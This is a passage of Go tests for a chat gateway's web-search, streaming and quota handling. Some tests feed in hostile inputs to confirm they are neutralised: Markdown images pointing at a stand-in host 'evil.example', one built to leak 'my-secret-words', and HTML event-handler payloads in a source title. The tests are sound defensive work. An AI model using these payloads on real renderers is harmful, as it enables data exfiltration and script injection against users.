		screen = r.screen
	}
	if want := "Look ! [x] (evil.example/?q=hi) here [tea](https://en.wikipedia.org/wiki/Tea) or [bad] (evil.example/b)."; r.screen != want {
		t.Errorf("the screen\n     %q\nwant %q", r.screen, want)
	}
	raw := strings.Join(r.raw, "\n")
	for event, n := range map[string]int{`"live":{"event":"search","phase":"searching","query":"tea in london"}`: 1, `"live":{"event":"search","phase":"searching"}`: 1,
		`"live":{"event":"search","phase":"reading","results":3}`: 1, "third": 0, "bomb": 0} {
		if got := strings.Count(raw, event); got != n {
			t.Errorf("%s is sent %d times, want %d\n%s", event, got, n, raw)
		}
	}
	var tail map[string]any
	json.Unmarshal([]byte(r.tail), &tail)
	expect(t, "the last block", tail, map[string]string{"dendra.search.status": `"searched"`, "dendra.live.matches": "true", "dendra.served_as.stream": `"live"`})
}

// A miner that begins again takes its words back. None of them returns with the first sign of the new run.
func TestLiveWordsOfASearchBegunAgain(t *testing.T) {
	b := newSearchBench(t, "sources", "", nil, func(s *scribe) {
		s.write("An old beginning ")
		time.Sleep(2 * livePace)
		s.again()
		s.status(live.StatusReasoning)
		time.Sleep(2 * livePace)
		s.write("The new words.")
		s.end()
		time.Sleep(2 * livePace)
		s.envelope(searched("The new words.", "tea", nil, teaPage))
	})
	r := b.question(askWords + "," + askSearch)
	again := false
	for {
		name, ok := r.see(30 * time.Second)
		if !ok {
			break
		}
		again = again || name == "restart new_run"
		if again && !strings.HasPrefix("The new words.", r.screen) {
			t.Fatalf("the screen holds %q after %s", r.screen, name)
		}
	}
	if !again || r.screen != "The new words." {
		t.Errorf("%q, the screen ends with %q", r.seen, r.screen)
	}
	b.paidOnce()
}

// Without the field, a piece of a search is ignored and the words stay as they are.
func TestLiveWordsWithoutASearch(t *testing.T) {
	const text = "Look ![x](https://evil.example/) "
	b := newSearchBench(t, "web", "bing:20", nil, func(s *scribe) {
		s.deliver(s.sealer.Searching("tea"))
		s.write(text)
		s.end()
		time.Sleep(300 * time.Millisecond) // the words come first
		s.answer(text)
	})
	r := b.question(askWords)
	if names := r.rest(); names != "role, accepted, writing, finish stop, tail live {\"matches\":true}, done" || r.screen != text {
		t.Errorf("%s\n%q", names, r.screen)
	}
}

// Two questions at once have each their own offer, their own answer and one place each.
func TestSearchesAtOnce(t *testing.T) {
	b := newSearchBench(t, "web", "bing:20", map[string]string{"DENDRA_FREE_MAX_INFLIGHT_IP": "8"}, nil)
	var all sync.WaitGroup
	for range 4 {
		all.Go(func() {
			ask := b.g.readSearch(json.RawMessage(`{}`), "203.0.113.9", "tok:x")
			g := ask.with(b.g)
			if g == b.g || g.jobs == b.g.jobs || b.g.asking != nil {
				t.Error("the question changes the gateway of the others")
			}
			ask.begin(g)
			if ask.offer != seal.OfferSearchAny {
				t.Errorf("offer %d", ask.offer)
			}
			ask.end(g)
		})
	}
	all.Wait()
	if used := b.webSearchesToday(); used != 0 {
		t.Errorf("%d places stay taken by questions that left no request", used)
	}
}

// verificationMode is the mode the chain answers with: 1 for one miner, 0 for several that vote.
func (b *wordsBench) verificationMode(mode string) {
	b.t.Helper()
	chain := strings.Replace(settleBenchChain, `"verification_mode":1`, `"verification_mode":`+mode, 1)
	if err := os.WriteFile(filepath.Join(b.dir, "bin", "dendrad"), []byte(chain), 0700); err != nil {
		b.t.Fatal(err)
	}
}

// Several miners that vote have sources that differ, so every search is refused then: the page must not offer one.
func TestTheModelsOfACommitteeThatVotes(t *testing.T) {
	for mode, want := range map[string]string{"1": `"sources"`, "0": "null", `"soon"`: "null"} {
		b := newSearchBench(t, "sources", "", nil, func(*scribe) {})
		b.verificationMode(mode)
		b.g.share.answered("dm1", true, noProof, "")
		_, doc := serveFree(b.g, "GET", "/v1/models", "", benchClient, nil)
		expect(t, "verification mode "+mode, doc, map[string]string{"data.0.web_search": want, "data.0.object": `"model"`})
	}
}

// A search asked all the same is refused before any miner reads it, and the question is answered.
func TestASearchAskedOfACommitteeThatVotes(t *testing.T) {
	var offer seal.Offer
	b := newSearchBench(t, "web", "", map[string]string{"DENDRA_COMMITTEE_K": "1"}, func(s *scribe) { offer = s.offer(); s.answer("Tea is good.") })
	b.verificationMode("0")
	code, doc, raw := b.reply(askSearch)
	expect(t, "several miners", doc, map[string]string{"choices.0.message.content": `"Tea is good."`, "dendra.search.status": `"refused"`,
		"dendra.search.reason": `"several_answers"`, "dendra.search.offered": "null"})
	if code != 200 || offer != seal.OfferText || b.webSearchesToday() != 0 {
		t.Errorf("HTTP %d, offer %d, %d web searches counted: %s", code, offer, b.webSearchesToday(), raw)
	}
}

// When every model refuses the question, the visitor reads the refusal, and not an empty answer.
func TestASearchThatNoModelTakes(t *testing.T) {
	g, stub := freeGateway(t, map[string]string{"DENDRA_FREE_MAX_FEE_UDNDR": "3000", "DENDRA_MAX_PROMPT_CHARS": "100"})
	stub.infos = []modelInfo{
		{id: "text-a", kind: "MODEL_KIND_TEXT", minFee: 3_000, priceIn: 1, priceOut: 1, priced: true},
		{id: "text-b", kind: "MODEL_KIND_TEXT", minFee: 3_000, priceIn: 1, priceOut: 1, priced: true},
	}
	var tried []string
	g.jobs = freeClientStub{stub, func(_, model string, _ int64, meter *txMeter) (*jobResult, error) {
		tried = append(tried, model)
		meter.add(txRecord{sub: "open-job", class: txCheckRefused, fee: 100})
		return nil, &openJobRefusal{errors.New("opening refused"), "no_covering_miner", "no miner serves it now"}
	}}
	g.share = newSearchShare("sources", []string{everyModel}, "", t.TempDir(), t.Logf)
	user := "user"
	question := []chatMessage{{role: &user, rawContent: json.RawMessage(`"hi"`), isObject: true}}
	answer, out := (&searchAsk{keys: []string{"ws:ip:a", "ws:k"}}).with(g).runFree(question, "auto", "a", "k", 32)
	if out.fail == nil || out.fail.http != 502 || out.fail.code != "no_covering_miner" || !strings.Contains(answer, "no miner serves it now") {
		t.Errorf("%q %+v", answer, out.fail)
	}
	if got := strings.Join(tried, " "); got != "text-a text-b" {
		t.Errorf("the models asked are %q, want each one once", got)
	}
}

// A search whose opening failed in its block used the tokens of its question. The same question without its search, on a
// model that can only pay for that, uses none again.
func TestAFailedSearchChargesItsTokensOnce(t *testing.T) {
	for name, class := range map[string]txClass{"paid for": txIncludedFailed, "never paid for": txCheckRefused} {
		g, stub := freeGateway(t, map[string]string{"DENDRA_FREE_MAX_FEE_UDNDR": "3000", "DENDRA_MAX_PROMPT_CHARS": "100"})
		stub.infos = []modelInfo{
			{id: "text-a", kind: "MODEL_KIND_TEXT", minFee: 3_000, priceIn: 1, priceOut: 1, priced: true},
			{id: "text-b", kind: "MODEL_KIND_TEXT", minFee: 3_000, priceIn: 2_000_000, priceOut: 2_000_000, priced: true},
		}
		var tried []string
		g.jobs = freeClientStub{stub, func(_, model string, _ int64, meter *txMeter) (*jobResult, error) {
			tried = append(tried, model)
			if model == "text-a" {
				meter.add(txRecord{sub: "open-job", class: class, fee: 100})
				return nil, &openJobRefusal{errors.New("opening refused"), "no_covering_miner", "opening refused"}
			}
			meter.add(txRecord{sub: "open-job", class: txIncludedOK, fee: 100})
			text := "yes"
			return &jobResult{ServedModel: model, Answer: &text}, nil
		}}
		g.share = newSearchShare("sources", []string{everyModel}, "", t.TempDir(), t.Logf)
		g.quota.roll()
		g.quota.ip["ip:a"], g.quota.ip["k"] = 5000, 5000 // of the questions before
		search := &searchAsk{keys: []string{"ws:ip:a", "ws:k"}}
		user := "user"
		question := []chatMessage{{role: &user, rawContent: json.RawMessage(`"hi"`), isObject: true}}
		answer, out := search.with(g).runFree(question, "auto", "a", "k", 32)
		if answer != "yes" || out.fail != nil || strings.Join(tried, " ") != "text-a text-b" || search.refused != searchPrice {
			t.Fatalf("%s: %q %+v, models %v, search refused for %q", name, answer, out.fail, tried, search.refused)
		}
		plain := promptTokens("User: hi\nAssistant:") + 32 // no search was made
		if byIP, byKey := g.quota.ip["ip:a"], g.quota.ip["k"]; byIP != 5000+plain || byKey != 5000+plain {
			t.Errorf("%s: %d address tokens and %d key tokens are used, want %d once", name, byIP-5000, byKey-5000, plain)
		}
	}
}

// tokensToday is what the visitor's address has used of its tokens.
func (b *wordsBench) tokensToday() (most int64) {
	b.g.quota.mu.Lock()
	defer b.g.quota.mu.Unlock()
	for key, n := range b.g.quota.ip {
		if strings.HasPrefix(key, "ip:") {
			most = max(most, n)
		}
	}
	return most
}

// emptyRound is a round whose web engines were wanted, and none of them asked: they rest, or the machine's pace is used.
func emptyRound(outcome websearch.Outcome, results ...websearch.Result) []websearch.Round {
	return []websearch.Round{{Query: "tea", At: searchedAt, Outcome: outcome, Web: websearch.WebFailed, Results: results}}
}

// A question that asked no web engine is not one of the visitor's ten, whatever its miner found elsewhere.
func TestASearchThatAskedNoEngineTakesNoPlace(t *testing.T) {
	page := teaPage
	page.Number = 1
	bing := []websearch.Asked{did("bing", websearch.WebFailed)}
	for name, c := range map[string]struct {
		envelope websearch.Envelope
		places   int64
	}{
		"the engines rest": {websearch.Envelope{Answer: "ok", Status: websearch.StatusFailed, Reason: websearch.ReasonResting, Rounds: emptyRound(websearch.OutcomeFailed)}, 0},
		"the pace is used": {websearch.Envelope{Answer: "ok", Status: websearch.StatusFailed, Reason: websearch.ReasonPace, Rounds: emptyRound(websearch.OutcomeFailed)}, 0},
		"an open source":   {websearch.Envelope{Answer: "ok", Status: websearch.StatusSearched, Rounds: emptyRound(websearch.OutcomeFound, page)}, 0},
		"an engine failed": {searched("ok", "tea", bing, teaPage), 1},
	} {
		t.Run(name, func(t *testing.T) {
			b := newSearchBench(t, "web", "bing:20", nil, func(s *scribe) { s.envelope(c.envelope) })
			if code, doc, _ := b.reply(askSearch); code != 200 || at(doc, "dendra", "search", "web") != "failed" {
				t.Fatalf("%d %v", code, doc)
			}
			if n := b.webSearchesToday(); n != c.places {
				t.Errorf("%d places are used, want %d", n, c.places)
			}
		})
	}
}

// The visitor pays the longest path in tokens only when a search may have been made. The tokens of a day that is over are
// not given back to the next one.
func TestTheTokensOfASearchThatWasNotMade(t *testing.T) {
	plain := promptTokens("User: hi\nAssistant:") + 32
	longest := plain + searchInTok + searchOutTok
	for name, c := range map[string]struct {
		miner func(*scribe)
		want  int64
	}{
		"an old miner": {func(s *scribe) { s.answer("yes") }, plain},
		"not needed":   {func(s *scribe) { s.envelope(websearch.Envelope{Answer: "ok", Status: websearch.StatusNotNeeded}) }, plain},
		"off":          {func(s *scribe) { s.envelope(websearch.Envelope{Answer: "ok", Status: websearch.StatusOff}) }, plain},
		"busy": {func(s *scribe) {
			s.envelope(websearch.Envelope{Answer: "ok", Status: websearch.StatusFailed, Reason: websearch.ReasonBusy})
		}, plain},
		"searched":       {func(s *scribe) { s.envelope(searched("ok", "tea", nil, teaPage)) }, longest},
		"cannot be read": {func(s *scribe) { s.seal("x", seal.FormEnvelope, true) }, longest},
	} {
		t.Run(name, func(t *testing.T) {
			b := newSearchBench(t, "sources", "", nil, c.miner)
			b.reply(askSearch)
			if used := b.tokensToday(); used != c.want {
				t.Errorf("%d tokens are used, want %d", used, c.want)
			}
			b.paidOnce()
			b.money("after the payment", b.longFee()+612+400, 0) // the escrow stays the longest path
			b.until("the payment", 20*time.Second, func() bool { return len(b.files()) == 0 })
			if used := b.tokensToday(); used != c.want {
				t.Errorf("%d tokens are used after the payment, want %d", used, c.want)
			}
			again := newQuotaState(b.g.cfg.quotaFile, b.g.cfg.freeTokDay, b.g.cfg.freeTokIP, t.Logf)
			again.salt, again.budgetDay = b.g.quota.salt, b.g.quota.budgetDay
			if err := again.load(); err != nil {
				t.Fatal(err)
			}
			for key, used := range again.ip {
				if used != c.want {
					t.Errorf("%s has %d tokens after a restart, want %d", key, used, c.want)
				}
			}
		})
	}
}

// The relay refuses the sealed question, so no miner ever had it: neither its place nor the tokens of its search are used.
func TestAQuestionThatReachedNoMiner(t *testing.T) {
	for name, c := range map[string]struct {
		refuse         int // deposits that the relay refuses
		places, tokens int64
	}{"never handed over": {9, 0, 0}, "handed over at the second try": {1, 1, searchInTok + searchOutTok}, "no answer": {0, 1, searchInTok + searchOutTok}} {
		b := &wordsBench{settleBench: newSettleBench(t, t.TempDir(), map[string]string{"DENDRA_WEB_SEARCH": "web", "DENDRA_WEB_SEARCH_MODELS": "all", "DENDRA_CONFIG_URL": "https://net.example/info", "DENDRA_TIMEOUT": "1"})}
		b.refuse, b.silent = c.refuse, true
		b.networkFile("WEB_SEARCH=bing:20")
		code, doc := serveFree(b.g, "POST", "/v1/chat/completions", `{"messages":[{"role":"user","content":"hi"}],`+askSearch+`}`, benchClient,
			map[string]string{"X-Dendra-Trial": takeToken(t, b.g, benchClient)})
		if code != 504 {
			t.Fatalf("%s: %d %v", name, code, doc)
		}
		if n := b.webSearchesToday(); n != c.places {
			t.Errorf("%s: %d places are used, want %d", name, n, c.places)
		}
		if n, want := b.tokensToday(), promptTokens("User: hi\nAssistant:")+32+c.tokens; n != want {
			t.Errorf("%s: %d tokens are used, want %d", name, n, want)
		}
	}
}

// A model whose miners stay silent leaves the first place, for the readers who ask for a search too.
func TestASilentModelLosesItsPlaceWithASearch(t *testing.T) {
	g, stub := freeGateway(t, map[string]string{"DENDRA_FREE_MAX_FEE_UDNDR": "30000"})
	stub.infos = []modelInfo{
		{id: "text-a", kind: "MODEL_KIND_TEXT", minFee: 3_000, priceIn: 1, priceOut: 1, priced: true},
		{id: "text-b", kind: "MODEL_KIND_TEXT", minFee: 3_000, priceIn: 1, priceOut: 1, priced: true},
	}
	var tried []string
	g.jobs = freeClientStub{stub, func(_, model string, _ int64, meter *txMeter) (*jobResult, error) {
		tried = append(tried, model)
		meter.add(txRecord{sub: "open-job", class: txIncludedOK, fee: 100})
		r := &jobResult{ServedModel: model, waited: 90 * time.Second} // a search is slow, and says nothing of the model
		if model == "text-b" {
			text := "yes"
			r.Answer = &text
		}
		return r, nil
	}}
	g.share = newSearchShare("sources", []string{everyModel}, "", t.TempDir(), t.Logf)
	user := "user"
	for range 4 {
		ask := &searchAsk{keys: []string{"ws:ip:a", "ws:k"}}
		ask.with(g).runFree([]chatMessage{{role: &user, rawContent: json.RawMessage(`"hi"`), isObject: true}}, "auto", "a", "k", 32)
	}
	if got := strings.Join(tried, " "); got != "text-a text-b text-b text-b" {
		t.Errorf("the models tried are %s", got)
	}
	if _, seen := g.speed.seen["text-b"]; seen {
		t.Error("an answered search gives a speed")
	}
}

// A site chooses its own title. It is shown without a mark, as the answer is.
func TestTheTitleOfASourceHoldsNoMark(t *testing.T) {
	const title = "Tea <svg onload=alert(1)> <iframe srcdoc=x> <details ontoggle=alert(1) open> </b><!--"
	b := newSearchBench(t, "sources", "", nil, func(s *scribe) {
		s.envelope(searched("ok", "tea", nil, websearch.Result{Title: title, Address: teaPage.Address, Text: "x"}))
	})
	_, doc, _ := b.reply(askSearch)
	got, _ := at(doc, "dendra", "search", "sources", 0, "title").(string)
	if left := leftOpen(got); left != "" || !strings.HasPrefix(got, "Tea < svg onload") {
		t.Errorf("the title %q holds %q", got, left)
	}
}

// An image hidden in the target of a link that no bracket opens: a program that shows Markdown reads on and finds it.
func TestAnImageInsideTheTargetOfALink(t *testing.T) {
	const text = "Tea is good. x](https://en.wikipedia.org/wiki/![x](//evil.example/my-secret-words)) and more words here."
	b := newSearchBench(t, "web", "bing:20", nil, func(s *scribe) {
		s.write(text)
		time.Sleep(2 * livePace)
		s.end()
		s.envelope(searched(text, "tea", []websearch.Asked{did("bing", websearch.WebFound)}, teaPage))
	})
	_, doc, _ := b.reply(askSearch)
	final, _ := at(doc, "choices", 0, "message", "content").(string)
	r := b.question(askWords + "," + askSearch)
	r.rest()
	for where, shown := range map[string]string{"the reply": final, "the live words": r.screen} {
		if left := leftOpen(shown); left != "" || !strings.HasPrefix(shown, "Tea is good.") {
			t.Errorf("%s: %q holds %q", where, shown, left)
		}
	}
}

// Once nothing more is shown before the sealed answer, a new piece is not worth reading the text again.
func TestLiveWordsThatStoppedAreNotReadAgain(t *testing.T) {
	refused := false
	l := &liveReply{limit: 1 << 14, search: &searchAsk{offer: seal.OfferSearch}, w: httptest.NewRecorder(), logf: t.Logf, leave: func() {},
		check: func(string) bool { return refused }}
	l.take(live.Piece{Kind: live.KindText, Payload: []byte("The first words. ")})
	shown := l.shown
	refused, l.next = true, time.Time{}
	l.take(live.Piece{Kind: live.KindText, Payload: []byte("The next ones. ")})
	before := l.plain
	l.take(live.Piece{Kind: live.KindText, Payload: []byte("More of them. ")})
	l.take(live.Piece{Kind: live.KindEnd})
	if !l.stopped || shown == 0 || l.shown != shown || l.plain != before {
		t.Errorf("stopped %v, %d then %d bytes shown, the text is read again: %q", l.stopped, shown, l.shown, l.plain)
	}
	l.finish("The first words. Then others.", "stop", usage{}, &dendraMeta{ServedAs: map[string]any{}})
	if l.search.offered() && strings.Contains(l.w.(*httptest.ResponseRecorder).Body.String(), "differs") {
		t.Error("the words shown before are taken back")
	}
}

// Tokens given back on another day are not that day's.
func TestTokensOfYesterdayAreNotGivenBackToday(t *testing.T) {
	q := newQuotaState("", 1000, 1000, t.Logf)
	now := time.Date(2027, 1, 2, 23, 59, 0, 0, time.UTC)
	q.now = func() time.Time { return now }
	first := q.today()
	q.roll()
	q.ip["ip:a"] = 300
	q.giveTokensBack([]string{"ip:a", "k"}, 100, first)
	if q.ip["ip:a"] != 200 || len(q.ip) != 1 {
		t.Errorf("%v after 100 of 300 came back", q.ip)
	}
	now = now.Add(time.Hour)
	if q.today() == first {
		t.Fatal("the same day")
	}
	q.roll()
	q.ip["ip:a"] = 300
	if q.giveTokensBack([]string{"ip:a"}, 100, first); q.ip["ip:a"] != 300 {
		t.Errorf("%v: the tokens of yesterday came back today", q.ip)
	}
}

// Each model is announced with what the miners that answered on it can do.
func TestTheModelsSayWhoSearchesOnEach(t *testing.T) {
	b := newSearchBench(t, "sources", "", nil, func(s *scribe) { s.answer("yes") })
	b.reply(`"temperature":1`)
	if m := b.g.share.miners["dm1"]; m.At == 0 {
		t.Error("the answer is not counted")
	}
	g, stub := freeGateway(t, nil)
	stub.infos = []modelInfo{
		{id: "text-a", kind: "MODEL_KIND_TEXT", minFee: 3_000, priceIn: 1, priceOut: 1, priced: true},
		{id: "text-b", kind: "MODEL_KIND_TEXT", minFee: 3_000, priceIn: 1, priceOut: 1, priced: true},
	}
	g.share = newSearchShare("sources", []string{everyModel}, "", t.TempDir(), t.Logf)
	counted := &networkJobs{share: g.share}
	counted.countSearch(&submission{servedModel: "text-a"}, "new1", true)
	counted.countSearch(&submission{servedModel: "text-b"}, "old1", false)
	_, doc := serveFree(g, "GET", "/v1/models", "", benchClient, nil)
	expect(t, "two models", doc, map[string]string{"data.0.id": `"text-a"`, "data.0.web_search": `"sources"`, "data.1.id": `"text-b"`, "data.1.web_search": "null"})
}

// The answers of the network's own workload are counted, those that a restart finds waiting too.
func TestTheAnswersOfTheWorkloadAreCounted(t *testing.T) {
	for _, late := range []bool{false, true} {
		dir, folder := t.TempDir(), t.TempDir()
		g := deliveryGateway(t, dir, map[string]string{"DENDRA_WEB_SEARCH_COUNTS": folder})
		if g.share == nil || g.jobs.(*networkJobs).share != g.share {
			t.Fatal("the workload gateway counts nothing")
		}
		deliveryNetwork(t, g, dir, !late)
		jobs := g.jobs.(*networkJobs)
		jobs.share = g.share
		relay := jobs.relay.http.Transport
		jobs.relay.http.Transport = fixtureTransport(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { // a miner that can search
			resp, err := relay.RoundTrip(r)
			if err != nil {
				t.Error(err)
				return
			}
			defer resp.Body.Close()
			raw, _ := io.ReadAll(resp.Body)
			w.WriteHeader(resp.StatusCode)
			if resp.StatusCode == 200 && strings.HasPrefix(r.URL.Path, "/res/") {
				raw = []byte(strings.Replace(string(raw), "{", `{"web_search":true,`, 1))
			}
			w.Write(raw)
		}))
		res := deliveryPost(t, g, workloadPath)
		if late {
			if res.Code != 202 || len(g.share.miners) != 0 {
				t.Fatalf("before the answer: %d, %v", res.Code, g.share.miners)
			}
			if err := os.WriteFile(filepath.Join(dir, "relay-online"), nil, 0600); err != nil {
				t.Fatal(err)
			}
			res = deliveryPost(t, g, "/internal/workload/reconcile")
		}
		if res.Code != 200 || strings.Contains(res.Body.String(), "search") {
			t.Fatalf("late %v: %d %s", late, res.Code, res.Body)
		}
		public, err := loadConfig(envReader(map[string]string{"DENDRA_WEB_SEARCH": "sources", "DENDRA_WEB_SEARCH_MODELS": "all", "DENDRA_WEB_SEARCH_COUNTS": folder, "DENDRA_HOME": t.TempDir()}))
		if err != nil {
			t.Fatal(err)
		}
		share := newGateway(public, t.Logf).share
		if kind, _ := share.announced("bench-text"); kind != "sources" || share.everyMiner()["dm1"].Models["bench-text"] == 0 {
			t.Errorf("late %v: the public gateway says %q and knows %v", late, kind, share.everyMiner())
		}
	}
	if g := deliveryGateway(t, t.TempDir()); g.share != nil {
		t.Error("a workload gateway without the folder counts")
	}
}

// What the operator's list refuses is not put on the reader's screen while the miner searches for it, as in the last block.
func TestLiveQueryOfASearchThatTheOperatorRefuses(t *testing.T) {
	b := newSearchBench(t, "sources", "", nil, func(s *scribe) {
		s.deliver(s.sealer.Searching("zanzibar ferries"))
		s.deliver(s.sealer.Searching("tea in london"))
		time.Sleep(2 * livePace) // they are read before the answer
		s.envelope(searched("ok", "zanzibar ferries", nil, teaPage))
	})
	list := filepath.Join(t.TempDir(), "blocklist")
	if err := os.WriteFile(list, []byte("S1\tzanzibar\n"), 0600); err != nil {
		t.Fatal(err)
	}
	b.g.filter = testFilter(t, false)
	b.g.filter.cfg.patterns = loadBlocklistFile(envReader(map[string]string{"DENDRA_BLOCKLIST_FILE": list}), t.Logf)
	r := b.question(askWords + "," + askSearch)
	r.rest()
	raw := strings.Join(r.raw, "\n")
	for event, n := range map[string]int{`"live":{"event":"search","phase":"searching","query":"tea in london"}`: 1,
		`"live":{"event":"search","phase":"searching"}`: 1, "zanzibar": 0} {
		if got := strings.Count(raw, event); got != n {
			t.Errorf("%s is sent %d times, want %d\n%s", event, got, n, raw)
		}
	}
	var tail map[string]any
	json.Unmarshal([]byte(r.tail), &tail)
	expect(t, "the last block", tail, map[string]string{"dendra.search.queries.0.hidden": "true"})
}

// Who pays for a question and asks for a search reads why there is none, instead of an option silently ignored.
func TestAPaidQuestionIsToldWhyItHasNoSearch(t *testing.T) {
	for mode, reason := range map[string]string{"": searchSwitchedOff, "sources": searchNotHere} {
		g, _ := freeGateway(t, map[string]string{"DENDRA_FREE_UDNDR_DAY": "", "DENDRA_FREE_MAX_FEE_UDNDR": "",
			"DENDRA_WEB_SEARCH": mode, "DENDRA_WEB_SEARCH_MODELS": "all", "DENDRA_HOME": t.TempDir()})
		g.run = func([]chatMessage, string, string, string) (string, outcome) { return "paid answer", outcome{} }
		code, doc := serveFree(g, "POST", "/v1/chat/completions", `{"messages":[{"role":"user","content":"hi"}],`+askSearch+`}`, benchClient, nil)
		if code != 200 {
			t.Fatalf("DENDRA_WEB_SEARCH=%q: %d %v", mode, code, doc)
		}
		expect(t, "DENDRA_WEB_SEARCH="+mode, doc, map[string]string{"choices.0.message.content": `"paid answer"`,
			"dendra.search.status": `"refused"`, "dendra.search.reason": `"` + reason + `"`, "dendra.ignored_params": "[]"})
	}
}

// When a count cannot be saved, the visitor hears exactly that, and not that the day's web searches are used up.
func TestAFullDiskDoesNotUseUpTheSearchesOfTheDay(t *testing.T) {
	b := newSearchBench(t, "web", "bing:20", nil, func(s *scribe) { s.answer("Tea is good.") })
	token := takeToken(t, b.g, benchClient)
	temporary := b.g.quota.file + ".tmp" // a folder in its place: the counters cannot be written
	if err := os.Mkdir(temporary, 0700); err != nil {
		t.Fatal(err)
	}
	b.failing = func(path string) bool { // there is room again when the balance is read, just before the question is reserved
		if strings.HasPrefix(path, bankBalances) {
			os.Remove(temporary)
		}
		return false
	}
	code, doc := serveFree(b.g, "POST", "/v1/chat/completions", `{"model":"auto","messages":[{"role":"user","content":"hi"}],`+askSearch+`}`, benchClient,
		map[string]string{"X-Dendra-Trial": token})
	if code != 200 {
		t.Fatalf("%d %v", code, doc)
	}
	expect(t, "a full disk", doc, map[string]string{"choices.0.message.content": `"Tea is good."`,
		"dendra.search.offered": `"sources"`, "dendra.search.limited": `"not_counted"`})
}
